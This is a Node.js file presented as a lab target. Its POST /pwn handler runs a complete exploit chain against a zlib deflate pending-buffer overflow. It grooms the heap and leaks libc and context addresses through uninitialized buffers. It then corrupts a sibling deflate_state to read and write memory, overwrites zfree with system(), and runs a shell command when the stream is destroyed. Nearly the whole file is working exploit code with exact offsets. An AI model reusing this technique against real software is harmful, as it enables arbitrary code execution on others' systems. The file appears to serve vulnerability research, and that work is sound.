// vulnerable-server.js — lab target for the FORCE_STORED deflate pending-buffer overflow.
// An ordinary HTTP server that compresses request bodies with a zlib built via
// lab/build-zlib.sh (stock source + the upstream -DFORCE_STORED test hook). Run with
// LD_LIBRARY_PATH pointing at the built library; see README.md.
//
// Exploit chain in one POST /pwn:
//   walk:   uninitialized allocUnsafeSlow chunks -> libc base + predicted context address
//   read:   corrupt a sibling deflate_state -> flush echoes a chosen memory window back
//   write:  two ordered overflow blocks land a minimal 32-byte gadget (zfree=system,
//           opaque=cmd) over the victim stream's context
//   execute: V.destroy() -> Close -> deflateEnd -> TRY_FREE -> system(cmd)
const http = require('node:http');
const zlib = require('node:zlib');
const fs = require('node:fs');
const PORT = parseInt(process.env.LAB_PORT || '19422', 10);
const BIN_OFF = 0x212cd8n;
const SYSTEM_OFF = 0x5c2e0n;
const CMD = 'id>/tmp/dproof';
// Threadpool monopolization: with the DEFAULT threadpool (4 threads), glibc gives each
// worker thread its own arena, so X's pending_buf and V's deflate_state land in different
// arenas and the overflow cannot reach. Occupy N-1 threads with long-running deflates so
// every exploit stream's first-write serializes onto the single remaining thread/arena,
// recreating single-arena layout determinism WITHOUT UV_THREADPOOL_SIZE=1.
const NTHREADS = 4;  // default libuv threadpool size
let __monoPromise = null;
function monopolize() {
  // Idempotent: the blockers hold N-1 threads for the PROCESS LIFETIME. Re-monopolizing on
  // a retry /pwn would queue fresh blockers behind the still-running old ones and silently
  // break the thread pinning — so the first call's blockers are reused.
  if (__monoPromise) return __monoPromise;
  __monoPromise = monopolizeOnce();
  return __monoPromise;
}
function monopolizeOnce() {
  // Occupy NTHREADS-1 threads, each with ONE long-running deflate task: a single large
  // INCOMPRESSIBLE write (random bytes) is one threadpool task with no inter-task gap, so
  // the thread is held continuously for seconds. Re-fed small writes leave gaps between
  // tasks that the exploit's streams can interleave into (fatal under a debugger's slower
  // scheduling). Buffers are allocated once and reused; random content forces deflate to
  // do maximal work per byte. Resolve only once every blocker has produced output (i.e.
  // claimed a distinct thread). Exploit streams then serialize onto the remaining
  // thread/arena.
  const crypto = require('node:crypto');
  return new Promise((resolve) => {
    let started = 0;
    const blockers = [];
    for (let i = 0; i < NTHREADS - 1; i++) {
      const b = zlib.createDeflateRaw({ memLevel: 9, level: 9 });
      b.on('data', () => {});            // consume output -> no backpressure stall
      const buf = crypto.randomBytes(256 * 1024 * 1024);   // 256 MiB, incompressible
      const pump = () => { b.write(buf, pump); };
      b.resume();
      b.once('data', () => { if (++started === NTHREADS - 1) resolve(blockers); });
      pump();
      blockers.push(b);
    }
  });
}
// No --expose-gc: force major GC via V8 old-space allocation pressure. The d-stream
// contexts (C++ ZlibContext objects on the main heap) are reclaimed only when their JS
// wrappers are GC'd, which frees the recycled chunks the walker probes. Large short-lived
// allocations push old space over the GC trigger; the loop yields so the GC can run.
async function gcHard() {
  // Reliable major GC without --expose-gc: build retained-then-dropped old-space pressure
  // so V8 is forced through full mark-compact, and yield many times so the weak-callback
  // finalizers (which free the ZlibContext wrappers) actually run before the walk.
  for (let round = 0; round < 12; round++) {
    let ring = [];
    for (let j = 0; j < 40000; j++) ring.push({ a: j, b: round, s: 'x'.repeat(8) });
    ring = null;
    // external memory pressure independently drives GC
    let ext = Buffer.allocUnsafe(8 * 1024 * 1024); ext[0] = round; ext = null;
    for (let y = 0; y < 4; y++) await new Promise((r) => setImmediate(r));
  }
}
const write = (s, b) => new Promise((ok) => s.write(b, ok));
const flush = (s) => new Promise((ok) => s.flush(zlib.constants.Z_SYNC_FLUSH, ok));
globalThis.__keep = [];
const isLibc = (v) => v >= 0x700000000000n && v < 0x800000000000n;
const isHeap = (v) => v > 0x100000000000n && v < 0x700000000000n;
// False-positive rejection: the genuine bin anchor sits at libc_base + BIN_OFF, and libc's
// base is page-aligned, so its low 12 bits are invariant (BIN_OFF & 0xfff). A recycled chunk
// carrying an unrelated libc-range value (code/data pointer) would otherwise be committed to
// and crash the read phase. u2 must be malloc-aligned (context objects are 16-byte aligned).
const isBinAnchor = (v) => isLibc(v) && (v & 0xfffn) === (BIN_OFF & 0xfffn);
const isCtxCand = (v) => isHeap(v) && (v & 0xfn) === 0n;

// primeBytes: X's first block carries the 64-byte prime (k = 0x220+F-69 = 0x1db+F);
// X's second block has no prime (k = 0x220+F-5 = 0x21b+F).
// X uses memLevel 1 (the proven grooming geometry: sibling state at pbX+0x220). The write
// config splits into TWO ordered blocks to fit X's 127-symbol tally budget: each X block
// re-overflows from pbX+0 (pending_out resets per block), so writeBodyHigh lands the HIGH
// fields (trees+sym, F>=2904) first, then writeBodyLow's SHORT block (covers only
// stateV+0..204) re-asserts the early fields WITHOUT touching the trees.
const PBCHUNK = 0x220;
function bodyFrom(defects, primeBytes) {
  const base = PBCHUNK - 5 - primeBytes;
  let total = 0;
  for (const [F] of defects) { total = Math.max(total, base + F + 8); }
  total += 32;
  const body = Buffer.alloc(total, 0);   // 0x00 filler: zero defects merge into RLE runs
  for (const [F, val, len] of defects) {
    const k = base + F;
    if (len === 8) body.writeBigUInt64LE(val, k);
    else body.writeUInt32LE(Number(val), k);
  }
  return body;
}

function readBody(u2) {
  return bodyFrom([
    [0, u2 + 0x188n, 8],
    [8, 113n, 4],
    [16, u2 + 0x50n, 8],        // pending_buf = scratch (marker writes 5B here)
    [24, 0x200n, 8],
    [32, u2, 8],                // pending_out = V's context (read target)
    [40, 0x2b0n, 8],            // pending = 688 (leak ctx[0..0x2b0] for the gadget)
    [172, 0n, 4],
    [180, 0n, 4],
    [196, 1n, 4],               // level = 1 (0x00 filler zeroes it; keep deflate_rle)
    [200, 3n, 4],
    [5900, 0n, 4],
  ], 64);
}

// write config, level=1 -> deflate_rle -> tally -> _tr_flush_block -> build_tree ->
// FORCE_STORED -> _tr_stored_block copies the gadget. Split into TWO ordered X writes to
// fit the ml1 127-symbol budget (each block re-overflows from pbX+0; later writes win per
// region). writeBodyHigh lands the HIGH state fields (tree descs at 2904..2968, sym
// cluster at 5888..5952). writeBodyLow is SHORT (its body ends at F~204, covering
// stateV+0..204) and re-asserts the early fields High zeroed, leaving the trees intact.
function writeBodyHigh(u2, stateV) {
  const pbX = stateV - 0x220n;
  return bodyFrom([
    [2904, stateV + 212n, 8],   // l_desc.dyn_tree = &dyn_ltree (in-state)
    [2920, pbX + 384n, 8],      // l_desc.stat_desc -> fake desc at pbX+384 (via descsBody)
    [2928, stateV + 2504n, 8],  // d_desc.dyn_tree = &dyn_dtree
    [2944, pbX + 416n, 8],      // d_desc.stat_desc -> fake desc at pbX+416
    [2952, stateV + 2748n, 8],  // bl_desc.dyn_tree = &bl_tree
    [2968, pbX + 416n, 8],      // bl_desc.stat_desc (shares the d desc; elems=30 covers bl)
    [5888, stateV + 0xC00n, 8], // sym_buf = heap[] region (re-inited by build_tree; MUST NOT
                                // overlap the descs at 2904..2976: tally writes ~800B)
    [5900, 0n, 4],
    [5904, 0x10000n, 4],        // sym_end = huge (no mid-write block split)
    [5932, 0n, 4],              // insert = 0
    [5936, 0n, 4],              // bi_buf = 0
    [5940, 0n, 4],              // bi_valid = 0
    [5952, 0x1000n, 8],         // high_water >= window_size -> skip tail zeroing
  ], 0);
}
function writeBodyLow(u2, stateV) {
  const pbX = stateV - 0x220n;
  return bodyFrom([
    [0, u2 + 0x188n, 8],
    [8, 113n, 4],               // status = 113 (0 is not a valid zlib status -> state check fails)
    [16, u2 + 0x1bbn, 8],       // pending_buf: content -> u2+0x1c0; the 5-byte block header
                                // lands at u2+0x1bb..0x1c0 (strm_.msg, unused), don't-care). Must
                                // NOT be u2+0x5b: the header would clobber ctx+0x58's high
                                // bytes (v8 callback context -> MakeCallback SIGSEGV).
    [40, 0n, 8],                // pending = 0
    [32, u2 + 0x1bbn, 8],       // pending_out = pending_buf (flush_pending reads the block)
    [96, pbX, 8],               // window = pbX (holds the pad+gadget after V.write)
    [104, 0x1000n, 8],          // window_size >= payload
    [152, 240n, 8],             // block_start = 240: the block copy grabs window[240..272]
                                // (the 32B gadget), skipping the 240B pad prefix
    [172, 0n, 4],
    [180, 0n, 4],
    [196, 1n, 4],               // level = 1 -> deflate_rle (tally path)
    [200, 3n, 4],               // strategy = Z_RLE (dispatch to deflate_rle)
  ], 0);
}

// gadget = the leaked context bytes (0x60..0x1e0) with only the exploit patches —
// every other context field (init_done_, refs_, work_req_, ...) is preserved so the
// end()/destroy() path survives. descs/cmd live in the window tail (pbX+384.., placed
// by descsBody), OUTSIDE the 384-byte copied region.
// gadget = 32 bytes -> context[0x1c0..0x1e0]: strm_.state/zalloc preserved, zfree=system,
// opaque=cmd. The After path's fields (next_out/avail_out/work_req_/v8 handles) are ALL
// outside the copy -> the finish completion runs clean; V.destroy() -> Close -> deflateEnd
// -> TRY_FREE -> zfree=system(opaque=cmd). The 5-byte header lands at ctx+0x1bb (msg, unused).
function gadget(system, stateV, ctx) {
  const p = Buffer.alloc(0x20, 0);
  ctx.copy(p, 0, 0x1c0, 0x1e0);                    // strm_.state + zalloc preserved
  p.writeBigUInt64LE(system, 0x10);                // context[0x1d0] strm_.zfree = system
  p.writeBigUInt64LE(stateV - 0x60n, 0x18);        // context[0x1d8] strm_.opaque = cmd ptr (pbX+448)
  return p;
}
// descsBody: X output lands [hdr5][content] in pbX; content = 379 zeros + desc_l + desc_dbl + cmd
// -> desc_l at pbX+384 (stateV-0xa0), desc_dbl at pbX+416 (stateV-0x80), cmd at pbX+448 (stateV-0x60).
function descsBody(stateV) {
  const p = Buffer.alloc(379 + 32 + 32 + 19 + 1, 0);
  const win = stateV - 0x220n;                     // pbX (ml1 pb chunk 0x220)
  const desc = (off, elems, maxLen) => {
    p.writeBigUInt64LE(0n, off);                   // static_tree = NULL (skipped when NULL)
    p.writeBigUInt64LE(win + 384n, off + 8);       // extra_bits -> readable (never indexed)
    p.writeUInt32LE(0x40000000, off + 16);         // extra_base = huge (never indexed)
    p.writeUInt32LE(elems, off + 20);              // elems
    p.writeUInt32LE(maxLen, off + 24);             // max_length
  };
  desc(379, 286, 15);                              // l (L_CODES)
  desc(379 + 32, 30, 15);                          // d/bl (D_CODES)
  p.write(CMD, 379 + 64, 'latin1');
  return p;
}

const srv = http.createServer((req, res) => {
  if (req.method === 'GET' && req.url === '/ping') { res.end('{"ok":true}'); return; }
  if (req.method === 'POST' && req.url === '/pwn') {
    req.on('data', () => {});
    req.on('end', async () => {
      const ph = (p, x) => console.log(JSON.stringify({ phase: p, ...x }));
      try { fs.unlinkSync('/tmp/dproof'); } catch {}
      const blockers = await monopolize();    // block until N-1 threads are confirmed busy
      globalThis.__blockers = blockers;
      for (let i = 0; i < 6; i++) {
        const d = zlib.createDeflateRaw({ memLevel: 1, strategy: zlib.constants.Z_RLE });
        d.resume();
        await write(d, Buffer.alloc(64, 0x41 + i));
        d.end();
        d.destroy();   // free the context via Close -> deflateEnd; reduces reliance on GC timing
      }
      await gcHard();
      for (let i = 0; i < 6; i++) {
        const h = zlib.createDeflateRaw({ memLevel: 1, strategy: zlib.constants.Z_RLE });
        h.resume();
        await write(h, Buffer.alloc(64, 0x60 + i));
        globalThis.__keep.push(h);
      }
      let u2 = null, binAnchor = null;
      const probes = [];
      for (let t = 0; t < 20; t++) {
        const b = Buffer.allocUnsafeSlow(480);
        probes.push(b);
        const q0 = b.readBigUInt64LE(0);
        const q8 = b.readBigUInt64LE(8);
        if (isBinAnchor(q0) && isCtxCand(q8)) { u2 = q8; binAnchor = q0; break; }
      }
      if (u2 === null) { res.end('{"ok":false,"why":"chain"}'); return; }
      const system = (binAnchor - BIN_OFF) + SYSTEM_OFF;
      ph('walked', { u2: '0x' + u2.toString(16), system: '0x' + system.toString(16) });
      globalThis.__probes = probes;
      const V = zlib.createDeflateRaw({ memLevel: 1, strategy: zlib.constants.Z_RLE });
      V.resume(); globalThis.__keep.push(V);
      const X = zlib.createDeflateRaw({ memLevel: 1, strategy: zlib.constants.Z_RLE });
      X.resume(); globalThis.__keep.push(X);
      const out = [];
      V.on('data', (c) => out.push(c));
      await write(X, Buffer.alloc(64, 0x58));
      await write(V, Buffer.alloc(64, 0x57));
      // phase 1: read
      await write(X, readBody(u2));
      await flush(X);
      await flush(V);
      const leaked = Buffer.concat(out);
      ph('read', { n: leaked.length });
      if (leaked.length < 0x2b0) { res.end(JSON.stringify({ ok: false, why: 'read', n: leaked.length })); return; }
      const ctx = Buffer.alloc(0x2b0);
      leaked.copy(ctx, 0, 0, 0x2b0);
      console.log('CTX ' + ctx.toString('hex'));
      const stateV = ctx.readBigUInt64LE(0x1c0);   // leaked strm_.state
      ph('stateV', { v: '0x' + stateV.toString(16) });
      // phase 2: write (two ordered X blocks: HIGH fields first, then the SHORT Low block)
      await write(X, writeBodyHigh(u2, stateV));
      await flush(X);
      ph('x2flushed', {});
      await write(X, writeBodyLow(u2, stateV));
      await flush(X);
      ph('x3flushed', {});
      await write(X, descsBody(stateV));   // descs land at pbX+384.. (survive the payload fill)
      await flush(X);
      ph('x4flushed', {});
      await write(V, Buffer.concat([Buffer.alloc(240, 0), gadget(system, stateV, ctx)]));
      ph('vwritten', {});
      await flush(V);   // tally runs (272 > MIN_LOOKAHEAD) -> block copy lands the gadget
      ph('vflushed', {});
      V.destroy();      // Close -> deflateEnd -> zfree=system(opaque=cmd)
      ph('destroyed', {});
      await new Promise((r) => setTimeout(r, 200));
      let proof = null;
      try { proof = fs.readFileSync('/tmp/dproof', 'latin1'); } catch {}
      res.setHeader('content-type', 'application/json');
      res.end(JSON.stringify({ ok: true, proof }));
    });
    return;
  }
  res.statusCode = 404; res.end('{}');
});
srv.listen(PORT, '127.0.0.1', () => console.log(JSON.stringify({ listening: PORT })));
